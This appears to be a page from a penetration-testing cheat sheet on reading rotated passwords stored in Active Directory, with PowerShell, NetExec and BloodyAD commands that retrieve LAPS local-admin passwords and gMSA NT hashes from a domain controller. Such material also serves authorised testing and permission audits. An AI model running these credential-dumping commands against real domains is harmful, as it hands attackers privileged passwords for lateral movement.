# LAPS & gMSA

Both **LAPS** (Local Administrator Password Solution) and **gMSA** (Group Managed Service Accounts) store automatically rotated passwords in Active Directory attributes readable by authorized principals.

---

## 1. LAPS (Legacy & Windows LAPS)

| Version | Password Attribute | Expiration Attribute |
| :--- | :--- | :--- |
| **Legacy LAPS** | `ms-Mcs-AdmPwd` | `ms-Mcs-AdmPwdExpirationTime` |
| **Windows LAPS** | `msLAPS-Password` / `msLAPS-EncryptedPassword` | `msLAPS-PasswordExpirationTime` |

{% tabs %}
{% tab title="Windows (PowerView / AD)" %}
```powershell
# Legacy LAPS
Get-DomainComputer -Identity '<TARGET_COMPUTER>' -Properties ms-Mcs-AdmPwd
Get-ADComputer -Filter {ms-Mcs-AdmPwdExpirationTime -like '*'} -Properties ms-Mcs-AdmPwd

# Windows LAPS
Get-ADComputer -Identity '<TARGET_COMPUTER>' -Properties msLAPS-Password
```
{% endtab %}
{% tab title="Linux (NetExec / BloodyAD)" %}
```bash
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M laps
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> get object '<TARGET_COMPUTER>$' --attr ms-Mcs-AdmPwd
```
{% endtab %}
{% endtabs %}

---

## 2. Group Managed Service Accounts (gMSA)

Members listed in `msDS-GroupMSAMembership` can read the gMSA's `msDS-ManagedPassword` attribute (containing its NT hash / Kerberos keys).

{% tabs %}
{% tab title="Windows (AD Module)" %}
```powershell
# Check which principals can read the gMSA password
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword

# Retrieve password blob (with GMSAPasswordReader or AD module)
Get-ADServiceAccount -Identity '<GMSA_NAME>' -Properties msDS-ManagedPassword
```
{% endtab %}
{% tab title="Linux (NetExec / BloodyAD)" %}
```bash
# Dump readable gMSA NT hashes via NetExec
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M gMSA

# Or via BloodyAD
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> get object '<GMSA_NAME>$' --attr msDS-ManagedPassword
```
{% endtab %}
{% endtabs %}

